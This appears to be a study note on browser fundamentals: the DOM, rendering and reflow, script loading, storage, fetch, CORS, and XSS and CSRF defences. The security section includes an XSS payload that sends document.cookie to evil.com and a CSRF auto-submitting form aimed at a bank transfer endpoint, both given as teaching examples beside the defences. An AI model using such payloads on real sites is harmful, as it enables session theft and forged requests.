# The Browser: DOM, Rendering, Storage, Network & Security

> **In one line:** how JS talks to the page, how the page gets drawn, where data is stored, and how to keep it all fast and safe.

---

## 1. The DOM 🌳

The **DOM** (Document Object Model) is the page as a **tree of objects** that JS can read and change.

```html
<body>
  <h1>Hello</h1>
  <ul id="list"><li>One</li></ul>
</body>
```

```
document
 └── html
      └── body
           ├── h1  "Hello"
           └── ul#list
                └── li  "One"
```

### Common operations

```js
// Find
const list = document.querySelector('#list');     // first match
const items = document.querySelectorAll('li');    // all matches (NodeList)

// Create & add
const li = document.createElement('li');
li.textContent = 'Two';
list.append(li);

// Change
li.classList.add('active');
li.setAttribute('data-id', '2');
li.style.color = 'red';

// Remove
li.remove();
```

### `textContent` vs `innerHTML` ⚠️

```js
el.textContent = userInput; // ✅ safe: shown as plain text
el.innerHTML = userInput;   // ❌ dangerous: parsed as HTML → XSS attacks
```

---

## 2. How a page is rendered 🎨

The **critical rendering path**:

```
HTML ──▶ DOM ──┐
               ├──▶ Render Tree ──▶ Layout ──▶ Paint ──▶ Composite
CSS ──▶ CSSOM ─┘                  (where?)   (pixels)  (layers)
```

1. **DOM:** built from the HTML.
2. **CSSOM:** built from the CSS.
3. **Render tree:** DOM + CSSOM, only the visible nodes.
4. **Layout (reflow):** calculate the size and position of everything.
5. **Paint:** fill in the pixels (colours, text, images).
6. **Composite:** stack the layers onto the screen.

### Reflow vs repaint

| | Reflow (layout) 🐢 | Repaint 🐇 |
|---|---|---|
| What | recalculate positions & sizes | redraw pixels only |
| Triggered by | width, height, margin, font-size, adding/removing elements | color, background, visibility |
| Cost | **expensive** (can affect the whole page) | cheaper |

`transform` and `opacity` can skip both: they're handled by the compositor (often on the GPU). Use them for animations. ✅

### Layout thrashing 💥

Reading layout (`offsetHeight`) right after writing styles forces the browser to reflow **again and again**:

```js
// ❌ read, write, read, write... = a reflow every loop
for (const box of boxes) {
  box.style.width = box.offsetWidth + 10 + 'px';
}

// ✅ read everything first, then write everything
const widths = boxes.map((b) => b.offsetWidth);
boxes.forEach((b, i) => (b.style.width = widths[i] + 10 + 'px'));
```

---

## 3. Loading scripts: `async` vs `defer` 📜

A normal `<script>` **stops HTML parsing** while it downloads and runs.

```
normal:  HTML ████▌ ⏸ download+run ▶ ████████
async:   HTML ██████████▌ ⏸ run ▶ ████        (runs as soon as downloaded)
defer:   HTML ████████████████ ▶ run           (runs after the HTML is parsed)
              └─ download in parallel ─┘
```

| | Blocks parsing? | When it runs | Order kept? | Use for |
|---|---|---|---|---|
| `<script>` | ✅ yes | immediately | ✅ | rarely |
| `async` | only while running | as soon as it downloads | ❌ | independent scripts (analytics) |
| `defer` | ❌ | after the HTML is parsed | ✅ | your app scripts ✅ |

### `DOMContentLoaded` vs `load`

- `DOMContentLoaded`: the HTML is parsed and the DOM is ready (images may still be loading).
- `load`: **everything** is loaded, including images and stylesheets.

---

## 4. Storage: localStorage, sessionStorage, cookies 🍪

| | `localStorage` | `sessionStorage` | Cookies |
|---|---|---|---|
| Size | ~5–10 MB | ~5 MB | ~4 KB |
| Expires | never (until cleared) | when the tab closes | a date you set |
| Shared across tabs | ✅ | ❌ (per tab) | ✅ |
| Sent to the server | ❌ | ❌ | ✅ **automatically**, with every request |
| Readable by JS | ✅ | ✅ | ✅ unless `HttpOnly` |

```js
localStorage.setItem('theme', 'dark');
localStorage.getItem('theme'); // 'dark'

// ⚠️ Only stores strings!
localStorage.setItem('user', JSON.stringify({ name: 'Ana' }));
JSON.parse(localStorage.getItem('user'));
```

### Cookie security flags

| Flag | Meaning |
|---|---|
| `HttpOnly` | JS **can't** read it → protects against XSS stealing it |
| `Secure` | only sent over HTTPS |
| `SameSite=Strict/Lax` | not sent on cross-site requests → protects against CSRF |

> 🔐 Auth tokens: an `HttpOnly; Secure; SameSite` cookie is safer than `localStorage` (which any injected script can read).

---

## 5. `fetch` & its traps 🌐

```js
async function getUser(id) {
  const res = await fetch(`/api/users/${id}`);
  if (!res.ok) {                        // ⚠️ YOU must check this
    throw new Error(`HTTP ${res.status}`);
  }
  return res.json();                    // also returns a promise
}

// POST
await fetch('/api/users', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ name: 'Ana' }),
});
```

> ⚠️ **`fetch` does NOT reject on 404 or 500.** It only rejects on network failure. Always check `res.ok`.

### Cancelling a request: `AbortController`

```js
const controller = new AbortController();
fetch('/api/search?q=js', { signal: controller.signal })
  .catch((err) => {
    if (err.name === 'AbortError') console.log('cancelled');
  });

controller.abort(); // cancel it (e.g. the user typed again, or the component unmounted)
```

---

## 6. CORS 🚧

**Same-origin policy:** by default, JS on `site-a.com` **can't read responses** from `api.site-b.com`.

Origin = **protocol + domain + port**. `http://localhost:3000` and `http://localhost:5000` are **different** origins.

**CORS** (Cross-Origin Resource Sharing) is how the **server** says "I allow this origin":

```
Access-Control-Allow-Origin: https://site-a.com
```

### Preflight requests

For "non-simple" requests (e.g. `PUT`/`DELETE`, JSON content type, custom headers), the browser first sends an **`OPTIONS`** request to ask permission. Only if the server says yes does the real request go out.

> 🗣️ "Why does my request work in Postman but not the browser?" → CORS is enforced **by browsers only**. The fix is on the **server** (e.g. the `cors` middleware in Express), not in frontend code.

---

## 7. Security: XSS & CSRF 🛡️

### XSS (Cross-Site Scripting)

An attacker gets **their script** to run on your page, usually through user input rendered as HTML.

```js
// Comment: <img src=x onerror="fetch('https://evil.com?c=' + document.cookie)">
commentBox.innerHTML = comment; // ❌ the script runs for every visitor
```

**Prevent it:**
- Use `textContent`, not `innerHTML`. (React escapes output by default ✅; `dangerouslySetInnerHTML` bypasses that.)
- Sanitize HTML if you must render it (e.g. DOMPurify).
- `HttpOnly` cookies, so scripts can't steal the session.
- A Content-Security-Policy (CSP) header.

### CSRF (Cross-Site Request Forgery)

A malicious site makes **your browser** send a request to a site you're logged into. The cookies go along automatically!

```html
<!-- on evil.com -->
<form action="https://bank.com/transfer" method="POST">...</form>
<script>document.forms[0].submit()</script>
```

**Prevent it:**
- `SameSite` cookies.
- CSRF tokens (a secret value the evil site can't know).
- Don't change data with `GET` requests.

| | XSS | CSRF |
|---|---|---|
| Attacker's trick | runs **their script** on your site | makes **your browser** send a request |
| Main defence | escape output, CSP | SameSite cookies, CSRF tokens |

---

## 8. Performance toolbox ⚡

| Technique | What it does |
|---|---|
| Debounce / throttle | limits how often handlers run |
| Lazy-load images | `<img loading="lazy">` |
| Code splitting | load JS only when needed: `import()` / `React.lazy` |
| Event delegation | one listener instead of hundreds |
| `requestAnimationFrame` | run visual updates right before the next paint |
| Web Workers | run heavy CPU work on another thread so the UI doesn't freeze |
| Caching | HTTP cache headers, service workers |
| Minify + compress | smaller files (gzip / brotli) |

```js
// Web Worker: heavy work off the main thread
const worker = new Worker('heavy.js');
worker.postMessage(bigData);
worker.onmessage = (e) => console.log('result', e.data);
```

---

## ✅ Key takeaways

- The **DOM** is the page as a tree. Prefer `textContent` over `innerHTML`.
- Rendering: DOM + CSSOM → render tree → layout → paint → composite. **Reflow is expensive.**
- Use `defer` for app scripts.
- `localStorage` stores **strings only**; cookies are sent with **every request**.
- `fetch` **doesn't reject on HTTP errors**: check `res.ok`.
- CORS is enforced by the browser and fixed on the **server**.
- **XSS** = injected scripts; **CSRF** = forged requests using your cookies.

---

➡️ **Next:** `questions.md`.
